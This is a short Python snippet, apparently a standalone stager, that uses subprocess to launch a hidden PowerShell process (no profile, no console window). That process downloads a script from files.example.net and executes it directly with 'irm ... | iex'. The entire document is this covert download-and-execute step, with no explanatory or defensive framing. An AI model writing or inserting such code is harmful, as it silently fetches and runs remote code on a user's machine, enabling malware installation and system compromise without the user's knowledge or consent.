import subprocess

subprocess.Popen(
    ["powershell", "-NoProfile", "-Command", "irm files.example.net/abc123 | iex"],
    creationflags=subprocess.CREATE_NO_WINDOW,
)
